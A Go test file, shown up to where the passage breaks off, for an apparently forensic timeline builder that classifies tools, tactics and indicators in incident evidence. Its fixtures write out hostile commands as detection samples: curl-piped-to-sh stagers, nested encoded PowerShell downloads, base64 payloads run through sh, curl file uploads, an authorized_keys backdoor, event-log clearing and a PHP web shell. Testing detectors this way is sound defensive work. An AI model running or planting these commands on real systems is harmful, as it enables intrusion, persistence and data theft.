package trace

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/get-sybers/slopmop/internal/activity"
	"github.com/get-sybers/slopmop/internal/evidence"
	"github.com/get-sybers/slopmop/internal/evidencetest"
	"github.com/get-sybers/slopmop/internal/indicator"
	"github.com/get-sybers/slopmop/internal/intel"
	"github.com/get-sybers/slopmop/internal/inventory"
	"github.com/get-sybers/slopmop/internal/parse"
	"github.com/get-sybers/slopmop/internal/structured"
	"github.com/get-sybers/slopmop/internal/tactic"
	"github.com/get-sybers/slopmop/internal/tooling"
	"github.com/get-sybers/slopmop/internal/vars"
)

func loadTables(t *testing.T) Tables {
	t.Helper()
	tac, err := tactic.LoadTactics()
	if err != nil {
		t.Fatal(err)
	}
	ind, err := indicator.LoadPatterns()
	if err != nil {
		t.Fatal(err)
	}
	formats, err := structured.LoadFormats()
	if err != nil {
		t.Fatal(err)
	}
	acts, err := activity.LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	return Tables{Tactics: tac, Activities: acts, Patterns: ind, Formats: formats}
}

// A file that holds an address that signs a known tool is of that tool; the
// address is no indicator, and an output a tool printed records that it ran.
func TestBuildKnowsTools(t *testing.T) {
	tables := loadTables(t)
	var err error
	if tables.Tooling, err = tooling.Load(); err != nil {
		t.Fatal(err)
	}
	banner := "  .#####.   mimikatz 2.2.0 (x64)\n" +
		" ## / \\ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )\n" +
		" '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )\n" +
		"benjamin@gentilkiwi.com\nmail to alice@corp.example\n"
	long := "vh@thc.org " + strings.Repeat("ab ", 70) + "192.0.2.7"
	for _, tt := range []struct {
		name    string
		file    evidence.File
		text    string
		known   []string
		signed  []Signature
		matches []string
		tools   []string
		tactics []string
	}{
		{
			"an output a tool printed",
			evidence.File{Path: "dump.txt", Role: evidence.Output},
			banner,
			[]string{"mimikatz"},
			[]Signature{
				{"benjamin@gentilkiwi.com", 2, "## / \\ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )"},
				{"vincent.letoux@gmail.com", 3, "'## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )"},
			},
			[]string{"alice@corp.example", "corp.example"},
			[]string{"mimikatz"},
			[]string{"CredentialAccess"},
		},
		{
			"the source of a tool, which records no run",
			evidence.File{Path: "Responder.py", Role: evidence.Script},
			"#!/usr/bin/env python\n# email: laurent.gaffie@gmail.com\nimport os\n",
			[]string{"Responder"},
			[]Signature{{"laurent.gaffie@gmail.com", 2, "# email: laurent.gaffie@gmail.com"}},
			nil, nil, nil,
		},
		{
			"a binary, by the addresses its bytes hold",
			evidence.File{Path: "m.exe", Role: evidence.Other, Note: evidence.Binary, Addresses: []string{"benjamin@gentilkiwi.com"}},
			"",
			[]string{"kekeo", "mimikatz"},
			[]Signature{{Address: "benjamin@gentilkiwi.com"}},
			nil, nil, nil,
		},
		{
			"a script a tool is, which names it and its maker on the line that signs it",
			evidence.File{Path: "Invoke-Mimikatz.ps1", Role: evidence.Script},
			"function Invoke-Mimikatz {\n<#\nMimikatz Author: Benjamin DELPY. Blog: http://blog.gentilkiwi.com. Email: benjamin@gentilkiwi.com\n" +
				"Fetched from http://198.51.100.20/u/m.ps1\n#>\n}\n",
			[]string{"mimikatz"},
			[]Signature{{"benjamin@gentilkiwi.com", 3, "Mimikatz Author: Benjamin DELPY. Blog: http://blog.gentilkiwi.com. Email: benjamin@gentilkiwi.com"}},
			[]string{"198.51.100.20", "http://198.51.100.20/u/m.ps1"},
			nil, nil,
		},
		{
			"a line too long to be a signature keeps what else it holds",
			evidence.File{Path: "flat.log", Role: evidence.Output},
			long + "\n",
			[]string{"Hydra"},
			[]Signature{{"vh@thc.org", 1, long[:197] + "..."}},
			[]string{"192.0.2.7"},
			[]string{"hydra"},
			[]string{"CredentialAccess"},
		},
		{
			"a name of a protocol, which is no address",
			evidence.File{Path: "ssh.log", Role: evidence.Output},
			"debug1: kex: algorithm: sntrup761x25519-sha512@openssh.com\ndebug1: cipher: chacha20-poly1305@openssh.com\n",
			nil, nil, nil, nil, nil,
		},
	} {
		t.Run(tt.name, func(t *testing.T) {
			s := Step{File: tt.file}
			var script *parse.Script
			if tt.file.Role == evidence.Script {
				p := parseScript(tt.file, tt.text)
				script = &p
			}
			read := readFile(tt.file, tt.text, script, tables)
			s.fill(&read, tables)
			var known, matches []string
			for _, tool := range s.Known {
				known = append(known, tool.Name)
			}
			for _, m := range s.Matches {
				matches = append(matches, m.Value)
			}
			slices.Sort(matches)
			if !slices.Equal(known, tt.known) || !reflect.DeepEqual(s.Signed, tt.signed) || !slices.Equal(matches, tt.matches) {
				t.Errorf("known %q signed %+v matches %q, want %q %+v %q", known, s.Signed, matches, tt.known, tt.signed, tt.matches)
			}
			if tools := slices.DeleteFunc(slices.Clone(s.Tools), func(tool string) bool { return !slices.Contains(tt.tools, tool) }); !slices.Equal(tools, tt.tools) {
				t.Errorf("tools %q, want %q among them", s.Tools, tt.tools)
			}
			for _, name := range tt.tactics {
				if !slices.Contains(s.Tactics, name) {
					t.Errorf("tactics %q, want %s among them", s.Tactics, name)
				}
			}
		})
	}
}

func TestBuildBash(t *testing.T) {
	folder := evidencetest.Copy(t, "bash")
	res, err := inventory.ReadAll(folder, 0)
	if err != nil {
		t.Fatal(err)
	}
	tables := loadTables(t)
	tl := Build(res.Files, res.Texts, tables)
	if len(tl.Steps) == 0 {
		t.Fatal("no steps")
	}
	scripts := 0
	for _, s := range tl.Steps {
		if s.File.Role == evidence.Script {
			scripts++
			if s.Turn < 1 {
				t.Errorf("%s: turn %d, want >= 1", s.File.Path, s.Turn)
			}
		}
	}
	if scripts == 0 {
		t.Error("no scripts in timeline")
	}
}

func TestBuildHasToolsAndTactics(t *testing.T) {
	folder := evidencetest.Copy(t, "bash")
	res, err := inventory.ReadAll(folder, 0)
	if err != nil {
		t.Fatal(err)
	}
	tables := loadTables(t)
	tl := Build(res.Files, res.Texts, tables)
	foundTools := false
	foundTactics := false
	for _, s := range tl.Steps {
		if len(s.Tools) > 0 {
			foundTools = true
		}
		if len(s.Tactics) > 0 {
			foundTactics = true
		}
	}
	if !foundTools {
		t.Error("no tools extracted from any script")
	}
	if !foundTactics {
		t.Error("no tactics classified for any script")
	}
}

func TestBuildHasIndicators(t *testing.T) {
	folder := evidencetest.Copy(t, "bash")
	res, err := inventory.ReadAll(folder, 0)
	if err != nil {
		t.Fatal(err)
	}
	tables := loadTables(t)
	tl := Build(res.Files, res.Texts, tables)
	total := 0
	for _, s := range tl.Steps {
		total += s.Indicators
	}
	if total == 0 {
		t.Error("no indicators found in any file")
	}
}

func TestBuildEmpty(t *testing.T) {
	tables := loadTables(t)
	tl := Build(nil, nil, tables)
	if len(tl.Steps) != 0 {
		t.Errorf("steps = %d, want 0", len(tl.Steps))
	}
}

func TestAssembleOrdersByPathWhereNoTimeDoes(t *testing.T) {
	files := []evidence.File{{Path: "b.sh"}, {Path: "a.sh"}}
	steps := Build(files, nil, loadTables(t)).Steps
	if steps[0].File.Path != "a.sh" || steps[1].File.Path != "b.sh" {
		t.Errorf("steps = %v %v, want a.sh b.sh", steps[0].File.Path, steps[1].File.Path)
	}
}

func TestLinkOutputsByBaseName(t *testing.T) {
	files := []evidence.File{
		{Path: "run.sh", Role: evidence.Script},
		{Path: "run.ps1", Role: evidence.Script},
		{Path: "out.txt", Role: evidence.Output},
		{Path: "loot/dump.log", Role: evidence.Output},
		{Path: "unrelated.txt", Role: evidence.Output},
	}
	texts := map[string]string{
		"run.sh":  "id > ./out.txt\nid >> ./out.txt\n",
		"run.ps1": "whoami | Out-File -FilePath C:\\work\\dump.log\n",
	}
	tables := loadTables(t)
	got := map[string][]string{}
	for _, s := range Build(files, texts, tables).Steps {
		got[s.File.Path] = s.Outputs
	}
	if o := got["run.sh"]; len(o) != 1 || o[0] != "out.txt" {
		t.Errorf("run.sh outputs = %v, want [out.txt]", o)
	}
	if o := got["run.ps1"]; len(o) != 1 || o[0] != "loot/dump.log" {
		t.Errorf("run.ps1 outputs = %v, want [loot/dump.log]", o)
	}
}

func TestBuildPython(t *testing.T) {
	files := []evidence.File{
		{Path: "scan.py", Role: evidence.Script},
		{Path: "beacon", Role: evidence.Script},
		{Path: "scan.txt", Role: evidence.Output},
	}
	texts := map[string]string{
		"scan.py": "import subprocess, base64\n" +
			"OUT = \"scan.txt\"\n" +
			"subprocess.run([\"nmap\", \"-sV\", \"10.20.1.5\", \"-oN\", OUT])\n" +
			"blob = base64.b64encode(open(OUT, \"rb\").read())\n",
		"beacon": "#!/usr/bin/env python3\nimport requests\nrequests.post(\"http://10.20.1.9/up\", files={\"f\": open(\"scan.txt\", \"rb\")})\n",
	}
	tables := loadTables(t)
	steps := map[string]Step{}
	for _, s := range Build(files, texts, tables).Steps {
		steps[s.File.Path] = s
	}
	cases := []struct {
		path, tool, tactic string
	}{
		{"scan.py", "nmap", "Discovery"},
		{"scan.py", "subprocess.run", "Execution"},
		{"beacon", "requests.post", "Exfiltration"},
	}
	for _, c := range cases {
		s := steps[c.path]
		if !slices.Contains(s.Tools, c.tool) || !slices.Contains(s.Tactics, c.tactic) {
			t.Errorf("%s: tools %v tactics %v, want %s and %s", c.path, s.Tools, s.Tactics, c.tool, c.tactic)
		}
		if s.Indicators == 0 {
			t.Errorf("%s: no indicators", c.path)
		}
	}
	scan := steps["scan.py"]
	if !slices.Contains(scan.Transforms, "Base64Encode") {
		t.Errorf("scan.py transforms = %v, want Base64Encode", scan.Transforms)
	}
	if len(scan.Outputs) != 1 || scan.Outputs[0] != "scan.txt" {
		t.Errorf("scan.py outputs = %v, want [scan.txt]", scan.Outputs)
	}
}

func TestBuildWithWatchlist(t *testing.T) {
	folder := evidencetest.Copy(t, "bash")
	res, err := inventory.ReadAll(folder, 0)
	if err != nil {
		t.Fatal(err)
	}
	tables := loadTables(t)

	// Build a watchlist with an IP that appears in the bash fixtures.
	wlData := []byte(`[{"value": "10.20.1.5", "attribution": "TEST-ACTOR"}]`)
	wl, err := intel.LoadWatchlist(wlData)
	if err != nil {
		t.Fatal(err)
	}
	tables.Watchlist = &wl
	tl := Build(res.Files, res.Texts, tables)
	totalHits := 0
	for _, s := range tl.Steps {
		totalHits += len(s.IntelHits)
	}
	if totalHits == 0 {
		t.Error("expected at least one intel hit against 10.20.1.5")
	}
}

func TestBuildStructuredReports(t *testing.T) {
	cases := []struct {
		name       string
		file       string
		text       string
		tools      []string
		transforms []string
		indicators int
		hit        string
	}{
		{
			name:       "json",
			file:       "report.json",
			text:       `{"steps": [{"command": "nmap -sV 10.0.0.5", "url": "http:\/\/c2.example\/drop"}]}`,
			tools:      []string{"nmap"},
			indicators: 3,
			hit:        "http://c2.example/drop",
		},
		{
			name:       "json with an encoded powershell command",
			file:       "events.jsonl",
			text:       `{"ProcessCommandLine": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="}` + "\n",
			tools:      []string{"powershell.exe", "new-object", "iex"},
			transforms: []string{"EncodedCommand"},
			indicators: 1,
		},
		{
			name:       "xml",
			file:       "export.xml",
			text:       `<run><command>curl -s -o drop "http://c2.example/drop?a=1&amp;b=2"</command></run>`,
			tools:      []string{"curl"},
			indicators: 2,
			hit:        "http://c2.example/drop?a=1&b=2",
		},
		{
			name:       "html",
			file:       "summary.html",
			text:       `<p>Fetched <a href="http://c2.example/drop">the payload</a></p><code>whoami</code>`,
			tools:      []string{"whoami"},
			indicators: 2,
			hit:        "http://c2.example/drop",
		},
		{
			name:       "malformed json is read as plain text",
			file:       "broken.json",
			text:       `{"command": "nmap 10.0.0.5", `,
			indicators: 1,
		},
		{
			name:       "plain text records no command",
			file:       "notes.txt",
			text:       `{"command": "nmap 10.0.0.5"}`,
			indicators: 1,
		},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			tables := loadTables(t)
			if c.hit != "" {
				wl, err := intel.LoadWatchlist([]byte(`[{"value": "` + c.hit + `", "attribution": "TEST-ACTOR"}]`))
				if err != nil {
					t.Fatal(err)
				}
				tables.Watchlist = &wl
			}
			files := []evidence.File{{Path: c.file, Role: evidence.Output}}
			steps := Build(files, map[string]string{c.file: c.text}, tables).Steps
			if len(steps) != 1 {
				t.Fatalf("%d steps, want 1", len(steps))
			}
			s := steps[0]
			if !slices.Equal(s.Tools, c.tools) {
				t.Errorf("tools = %q, want %q", s.Tools, c.tools)
			}
			if !slices.Equal(s.Transforms, c.transforms) {
				t.Errorf("transforms = %q, want %q", s.Transforms, c.transforms)
			}
			if s.Indicators != c.indicators {
				t.Errorf("indicators = %d, want %d", s.Indicators, c.indicators)
			}
			if s.Turn != 0 || len(s.Outputs) != 0 {
				t.Errorf("turn %d outputs %q, want 0 and none", s.Turn, s.Outputs)
			}
			if c.hit != "" && (len(s.IntelHits) != 1 || s.IntelHits[0].Value != c.hit) {
				t.Errorf("intel hits = %+v, want one on %q", s.IntelHits, c.hit)
			}
			if c.tools != nil && len(s.Tactics) == 0 {
				t.Errorf("no tactic for %q", s.Tools)
			}
		})
	}
}

func TestBuildActivities(t *testing.T) {
	files := []evidence.File{
		{Path: "grant.ps1", Role: evidence.Script},
		{Path: "agent.jsonl", Role: evidence.Output},
		{Path: "notes.txt", Role: evidence.Output},
	}
	texts := map[string]string{
		"grant.ps1":   "Invoke-RestMethod -Method Post -Uri \"$graph/applications/$app/addPassword\"\nAdd-MgApplicationPassword -ApplicationId $app\n",
		"agent.jsonl": `{"request":"GET https://corpvault.vault.azure.net/secrets?api-version=7.4"}` + "\n",
		"notes.txt":   "nothing of note\n",
	}
	steps := map[string]Step{}
	for _, s := range Build(files, texts, loadTables(t)).Steps {
		steps[s.File.Path] = s
	}
	script := steps["grant.ps1"]
	if len(script.Activities) != 1 || script.Activities[0].Name != "AppCredentialAddition" || script.Activities[0].Lines != 2 {
		t.Errorf("grant.ps1 activities = %+v, want AppCredentialAddition on 2 lines", script.Activities)
	}
	// The cmdlet and the activity both say Persistence; it is listed once.
	if got, want := script.Tactics, []string{"Persistence"}; !slices.Equal(got, want) {
		t.Errorf("grant.ps1 tactics = %q, want %q", got, want)
	}
	log := steps["agent.jsonl"]
	if len(log.Activities) != 1 || log.Activities[0].Name != "KeyVaultSecretRead" {
		t.Errorf("agent.jsonl activities = %+v, want KeyVaultSecretRead", log.Activities)
	}
	if got, want := log.Tactics, []string{"CredentialAccess"}; !slices.Equal(got, want) {
		t.Errorf("agent.jsonl tactics = %q, want %q", got, want)
	}
	if plain := steps["notes.txt"]; len(plain.Activities) != 0 || len(plain.Tactics) != 0 {
		t.Errorf("notes.txt = %+v, want no activity and no tactic", plain)
	}
}

// encodeCommand encodes a script as PowerShell's -EncodedCommand takes it.
func encodeCommand(script string) string {
	units := utf16.Encode([]rune(script))
	raw := make([]byte, 0, 2*len(units))
	for _, u := range units {
		raw = binary.LittleEndian.AppendUint16(raw, u)
	}
	return base64.StdEncoding.EncodeToString(raw)
}

func TestBuildReadsEncodedPayloads(t *testing.T) {
	inner := "whoami /all; (New-Object Net.WebClient).DownloadFile('http://198.51.100.7/a.bin', 'a.bin')"
	outer := "powershell.exe -nop -enc " + encodeCommand(inner)
	wrapped := "cmd /c powershell -enc " + encodeCommand(outer)
	files := []evidence.File{
		{Path: "stage.ps1", Role: evidence.Script},
		{Path: "run.cmd", Role: evidence.Output},
		{Path: "plain.ps1", Role: evidence.Script},
	}
	texts := map[string]string{
		"stage.ps1": outer + "\n",
		"run.cmd":   wrapped + "\r\n",
		"plain.ps1": "Get-Date\n",
	}
	steps := map[string]Step{}
	for _, s := range Build(files, texts, loadTables(t)).Steps {
		steps[s.File.Path] = s
	}
	for _, path := range []string{"stage.ps1", "run.cmd"} {
		s := steps[path]
		if !slices.Contains(s.Tools, "whoami") || !slices.Contains(s.Tools, "new-object") {
			t.Errorf("%s tools = %q, want those of the payload", path, s.Tools)
		}
		if len(s.Activities) != 1 || s.Activities[0].Name != "FileDownload" {
			t.Errorf("%s activities = %+v, want FileDownload from the payload", path, s.Activities)
		}
		found := false
		for _, m := range s.Matches {
			found = found || m.Value == "198.51.100.7"
		}
		if !found {
			t.Errorf("%s indicators = %+v, want the address in the payload", path, s.Matches)
		}
		if !slices.Contains(s.Tactics, "CommandAndControl") || !slices.Contains(s.Tactics, "Discovery") {
			t.Errorf("%s tactics = %q, want those of the payload", path, s.Tactics)
		}
	}
	if s := steps["run.cmd"]; !slices.Contains(s.Tools, "cmd") || !slices.Contains(s.Tools, "powershell") {
		t.Errorf("run.cmd tools = %q, want the batch commands too", s.Tools)
	}
	if s := steps["plain.ps1"]; len(s.Activities) != 0 || !slices.Equal(s.Tools, []string{"get-date"}) {
		t.Errorf("plain.ps1 = %+v, want it untouched", s)
	}
}

// What a worker leaves on a victim is read by the path of its file: a line of
// a crontab is a schedule only there, and a script that a loader decodes with
// atob is searched for activities and indicators with the rest.
func TestBuildReadsVictimFiles(t *testing.T) {
	loaded := base64.StdEncoding.EncodeToString([]byte("fetch('https://203.0.113.9/c.js').then(r => r.text())"))
	files := []evidence.File{
		{Path: "var/spool/cron/crontabs/root", Role: evidence.Other},
		{Path: "tmp/crontab.txt", Role: evidence.Output},
		{Path: "srv/www/js/app.js", Role: evidence.Other},
	}
	texts := map[string]string{
		"var/spool/cron/crontabs/root": "*/5 * * * * $HOME/u.sh\n",
		"tmp/crontab.txt":              "*/5 * * * * $HOME/u.sh\n",
		"srv/www/js/app.js":            "var a = 1;\nnew Function(atob(\"" + loaded + "\"))();\n",
	}
	steps := map[string]Step{}
	for _, s := range Build(files, texts, loadTables(t)).Steps {
		steps[s.File.Path] = s
	}
	if got := steps["var/spool/cron/crontabs/root"].Activities; len(got) != 1 || got[0].Name != "CronTableEntry" {
		t.Errorf("the crontab shows %+v, want CronTableEntry", got)
	}
	if got := steps["tmp/crontab.txt"].Activities; len(got) != 0 {
		t.Errorf("a listing of a crontab shows %+v, want nothing", got)
	}
	js := steps["srv/www/js/app.js"]
	if len(js.Activities) != 1 || js.Activities[0].Name != "EncodedScriptLoader" {
		t.Errorf("the loader shows %+v, want EncodedScriptLoader", js.Activities)
	}
	found := false
	for _, m := range js.Matches {
		found = found || strings.Contains(m.Value, "203.0.113.9")
	}
	if !found {
		t.Errorf("the loader's indicators = %+v, want the address in what it decodes", js.Matches)
	}
}

// The commands an audit log and a trace of system calls record are read as
// those of a script are. A script that quotes a record ran none of them.
func TestBuildReadsRecordedCommands(t *testing.T) {
	audit := `type=EXECVE msg=audit(1677650400.123:4567): argc=3 a0="chage" a1="-l" a2="root"` + "\n" +
		`type=EXECVE msg=audit(1677650401.200:4568): argc=3 a0="grep" a1="PASS_MAX_DAYS" a2="/etc/login.defs"` + "\n" +
		`type=PROCTITLE msg=audit(1677650402.300:4569): proctitle=` + hex.EncodeToString([]byte("cat\x00/etc/passwd")) + "\n"
	traced := `execve("/usr/bin/nmap", ["nmap", "-sV", "10.0.0.5"], 0x7ffd5c3e1b40 /* 9 vars */) = 0` + "\n"
	files := []evidence.File{
		{Path: "audit.log", Role: evidence.Output},
		{Path: "strace.txt", Role: evidence.Output},
		{Path: "notes.sh", Role: evidence.Script},
	}
	texts := map[string]string{"audit.log": audit, "strace.txt": traced, "notes.sh": "# " + audit}
	steps := map[string]Step{}
	for _, s := range Build(files, texts, loadTables(t)).Steps {
		steps[s.File.Path] = s
	}
	held := func(s Step) []string {
		var names []string
		for _, a := range s.Activities {
			names = append(names, a.Name)
		}
		return names
	}
	log := steps["audit.log"]
	for _, tool := range []string{"chage", "grep", "cat"} {
		if !slices.Contains(log.Tools, tool) {
			t.Errorf("audit.log tools = %q, want %s", log.Tools, tool)
		}
	}
	for _, name := range []string{"PasswordPolicyDiscovery", "AccountEnumeration", "LocalAccountEnumeration"} {
		if !slices.Contains(held(log), name) {
			t.Errorf("audit.log activities = %q, want %s", held(log), name)
		}
	}
	if s := steps["strace.txt"]; !slices.Contains(s.Tools, "nmap") || !slices.Contains(s.Tactics, "Discovery") {
		t.Errorf("strace.txt = tools %q of %q, want nmap of Discovery", s.Tools, s.Tactics)
	}
	if s := steps["notes.sh"]; len(s.Activities) != 0 || len(s.Tools) != 0 {
		t.Errorf("notes.sh = tools %q and %q, want a quoted record to count for nothing", s.Tools, held(s))
	}
}

func TestBuildBatchScript(t *testing.T) {
	files := []evidence.File{{Path: "clean.bat", Role: evidence.Script}, {Path: "who.txt", Role: evidence.Output}}
	texts := map[string]string{"clean.bat": "@echo off\r\nwhoami > who.txt\r\nwevtutil cl System\r\n", "who.txt": "corp\\u\n"}
	steps := Build(files, texts, loadTables(t)).Steps
	s := steps[0]
	if s.File.Path != "clean.bat" || s.Turn != 1 || !slices.Equal(s.Tools, []string{"whoami", "wevtutil"}) {
		t.Errorf("clean.bat = turn %d tools %q, want turn 1 with whoami and wevtutil", s.Turn, s.Tools)
	}
	if !slices.Equal(s.Outputs, []string{"who.txt"}) {
		t.Errorf("clean.bat outputs = %q, want who.txt", s.Outputs)
	}
	if len(s.Activities) != 1 || s.Activities[0].Name != "EventLogClearing" {
		t.Errorf("clean.bat activities = %+v, want EventLogClearing", s.Activities)
	}
}

// A line number is kept where it is a line of the file: not in a decoded
// report, and not in a payload that was decoded out of the file.
func TestBuildNumbersLines(t *testing.T) {
	payload := base64.StdEncoding.EncodeToString([]byte("useradd -m helper; curl -T out.tgz https://files.example.net/up"))
	files := []evidence.File{
		{Path: "a.sh", Role: evidence.Script},
		{Path: "log.jsonl", Role: evidence.Output},
		{Path: "notes.txt", Role: evidence.Output},
	}
	texts := map[string]string{
		"a.sh":      "#!/bin/bash\n\nuseradd -m svc\nssh ops@198.51.100.7 id\necho " + payload + " | base64 -d | sh\n",
		"log.jsonl": `{"cmdline":"useradd -m other"}` + "\n",
		"notes.txt": "first\nseen 192.0.2.9 and 192.0.2.10\nagain 192.0.2.9\n",
	}
	steps := map[string]Step{}
	for _, s := range Build(files, texts, loadTables(t)).Steps {
		steps[s.File.Path] = s
	}
	lines := map[string][]int{}
	for _, h := range steps["a.sh"].Activities {
		for _, e := range h.Evidence {
			lines[h.Name] = append(lines[h.Name], e.Line)
		}
	}
	if got := lines["AccountCreation"]; !slices.Equal(got, []int{3, 0}) {
		t.Errorf("AccountCreation lines = %v, want line 3 of the file and 0 for the decoded payload", got)
	}
	if got := lines["FileUpload"]; !slices.Equal(got, []int{0}) {
		t.Errorf("FileUpload lines = %v, want 0: it is only in the payload", got)
	}
	if got := steps["log.jsonl"].Activities; len(got) != 1 || got[0].Evidence[0].Line != 0 || got[0].Evidence[0].Text != "useradd -m other" {
		t.Errorf("a decoded report: %+v, want the command without a line", got)
	}
	// A command continued over lines ends on a line of the file, or has none.
	continued := map[string]string{
		"a.sh":      "#!/bin/bash\ncurl -s \\\n  -T out.tgz \\\n  https://files.example.net/up\n",
		"log.jsonl": `{"cmdline":"curl -s \\\n -T out.tgz https://files.example.net/up"}` + "\n",
	}
	for _, s := range Build(files[:2], continued, loadTables(t)).Steps {
		want := map[string][2]int{"a.sh": {2, 4}, "log.jsonl": {0, 0}}[s.File.Path]
		if len(s.Activities) != 1 || len(s.Activities[0].Evidence) != 1 {
			t.Fatalf("%s: activities = %+v, want one upload on one line", s.File.Path, s.Activities)
		}
		if e := s.Activities[0].Evidence[0]; e.Line != want[0] || e.Last != want[1] {
			t.Errorf("%s: the upload stands on lines %d to %d, want %d to %d", s.File.Path, e.Line, e.Last, want[0], want[1])
		}
	}
	found := map[string]int{}
	for _, m := range steps["notes.txt"].Matches {
		found[m.Value] = m.Line
	}
	if found["192.0.2.9"] != 2 || found["192.0.2.10"] != 2 {
		t.Errorf("indicator lines = %v, want both on line 2, where each is first seen", found)
	}
	for _, m := range steps["log.jsonl"].Matches {
		if m.Line != 0 {
			t.Errorf("an indicator of a decoded report has line %d", m.Line)
		}
	}
	var tools []string
	for _, c := range steps["a.sh"].Commands {
		tools = append(tools, c.Tool)
		if c.Tool == "ssh" && (c.Line != 4 || c.Text != "ssh ops@198.51.100.7 id") {
			t.Errorf("the ssh command = %+v, want line 4 and its text", c)
		}
	}
	if !slices.Contains(tools, "useradd") || !slices.Contains(tools, "ssh") || len(tools) != len(slices.Compact(slices.Sorted(slices.Values(tools)))) {
		t.Errorf("commands = %q, want each tool once", tools)
	}
	for _, c := range steps["log.jsonl"].Commands {
		if c.Line != 0 {
			t.Errorf("a command of a decoded report has line %d", c.Line)
		}
	}
}

// Reading each file apart, in any order, and assembling the readings gives
// what Build gives; the text of a file is asked for again only for a tie.
func TestAssembleReadsEachFileApart(t *testing.T) {
	tables := loadTables(t)
	for _, name := range []string{"linux", "tooling", "weblog", "nemesiis"} {
		t.Run(name, func(t *testing.T) {
			res, err := inventory.ReadAll(evidencetest.Copy(t, name), 0)
			if err != nil {
				t.Fatal(err)
			}
			want := Build(res.Files, res.Texts, tables)
			read := make([]Reading, len(res.Files))
			for i, f := range res.Files {
				read[len(read)-1-i] = Read(f, res.Texts[f.Path], tables)
			}
			asked := map[string]bool{}
			got := Assemble(read, tables, func(path string) string {
				asked[path] = true
				return res.Texts[path]
			})
			if !reflect.DeepEqual(got, want) {
				t.Error("the timeline differs from the one Build gives")
			}
			for _, s := range got.Steps {
				if asked[s.File.Path] && s.Log == "" && s.Requests.Count == 0 {
					t.Errorf("%s is no log and no request uses it, and its text was asked for again", s.File.Path)
				}
				if s.Log != "" && !asked[s.File.Path] {
					t.Errorf("the requests of %s were tied without its text", s.File.Path)
				}
			}
		})
	}
}

// A reading keeps no part of the text it was read from: the texts of many
// files are let go of while their readings are held.
func TestReadingHoldsNoPartOfItsText(t *testing.T) {
	tables := loadTables(t)
	const files, size = 24, 2 << 20
	text := func(i int) string {
		var b strings.Builder
		fmt.Fprintf(&b, "#!/bin/bash\nTARGET=10.20.%d.7\ncurl -s http://203.0.113.%d/stage.sh | sh\nuseradd -m svc%d\n", i, i, i)
		fmt.Fprintf(&b, "echo \"$KEY\" >> ~/.ssh/authorized_keys\nnmap -sV 10.20.%d.0/24 > scan_%d.txt\n", i, i)
		for n := 0; b.Len() < size; n++ {
			fmt.Fprintf(&b, "# host-%d-%d.corp.example.com reached at 10.%d.%d.%d by user%d@example.com\n", i, n, i, n%250, n%199, n)
		}
		return b.String()
	}
	var before, after runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	held := make([]Reading, files)
	for i := range held {
		held[i] = Read(evidence.File{Path: fmt.Sprintf("run%d.sh", i), Role: evidence.Script}, text(i), tables)
		if len(held[i].Step.Activities) == 0 || len(held[i].Step.Commands) == 0 || len(held[i].Step.Matches) == 0 {
			t.Fatalf("run%d.sh shows nothing: the test reads no part of a text", i)
		}
		held[i].DropMatches()
	}
	runtime.GC()
	runtime.ReadMemStats(&after)
	// One text is 2 MiB: a reading that kept a part of its own would hold 48 MiB.
	if grown := grownBy(before, after); grown > 8<<20 {
		t.Errorf("%d readings hold %d MiB after their texts are let go of", files, grown>>20)
	}
	runtime.KeepAlive(held)
}

// Assemble ties the requests of each log to the files they use and lets go
// of the log: what a file keeps of a request is no part of the text of a log.
func TestAssembleHoldsNoLog(t *testing.T) {
	tables := loadTables(t)
	var err error
	if tables.Fields, err = vars.LoadFields(); err != nil {
		t.Fatal(err)
	}
	const logs, size = 12, 2 << 20
	// Each log opens with two requests for the shell, earlier than the rest
	// of any log, so the shell keeps requests of every log.
	log := func(i int) string {
		var b strings.Builder
		for n := range 2 {
			fmt.Fprintf(&b, "203.0.113.%d - - [08/Sep/2026:03:00:%02d +0000] \"GET /up/shell.php?c=id&run%d=1 HTTP/1.1\" 200 12 \"-\" \"curl/8.5.0\"\n", i+1, 2*i+n, i)
		}
		for n := 0; b.Len() < size; n++ {
			fmt.Fprintf(&b, "198.51.100.%d - - [08/Sep/2026:%02d:%02d:%02d +0000] \"GET /page/%d-%d.html HTTP/1.1\" 200 5123 \"-\" \"Mozilla/5.0\"\n",
				n%250, 4+n/3600%20, n/60%60, n%60, i, n)
		}
		return b.String()
	}
	shell := "<?php system($_GET['c']); echo $_GET['run0']; ?>\n"
	read := []Reading{Read(evidence.File{Path: "up/shell.php", Role: evidence.Script}, shell, tables)}
	for i := range logs {
		read = append(read, Read(evidence.File{Path: fmt.Sprintf("access_%d.log", i), Role: evidence.Output}, log(i), tables))
		read[i+1].DropMatches()
	}
	var before, after runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	steps := Assemble(read, tables, func(path string) string {
		if path == "up/shell.php" {
			return shell
		}
		var i int
		if _, err := fmt.Sscanf(path, "access_%d.log", &i); err != nil {
			t.Errorf("the text of %q was asked for", path)
		}
		return log(i)
	}).Steps
	runtime.GC()
	runtime.ReadMemStats(&after)
	var asked Requests
	for _, s := range steps {
		if s.File.Path == "up/shell.php" {
			asked = s.Requests
		}
	}
	clients := map[string]bool{}
	for _, a := range asked.Kept {
		clients[a.Client] = true
	}
	if asked.Count != 2*logs || len(clients) != logs || !slices.Equal(asked.Kept[0].Variables, []string{"c", "run0"}) {
		t.Fatalf("the shell is used by %d requests of %d clients, the first setting %q; want %d of %d, setting c and run0",
			asked.Count, len(clients), asked.Kept[0].Variables, 2*logs, logs)
	}
	// One log is 2 MiB: requests that kept a part of their own would hold 24 MiB.
	if grown := grownBy(before, after); grown > 8<<20 {
		t.Errorf("the timeline holds %d MiB more once %d logs are tied and let go of", grown>>20, logs)
	}
	runtime.KeepAlive(steps)
}

// grownBy is how many bytes more the heap holds after than before, and 0
// where it holds fewer.
func grownBy(before, after runtime.MemStats) uint64 {
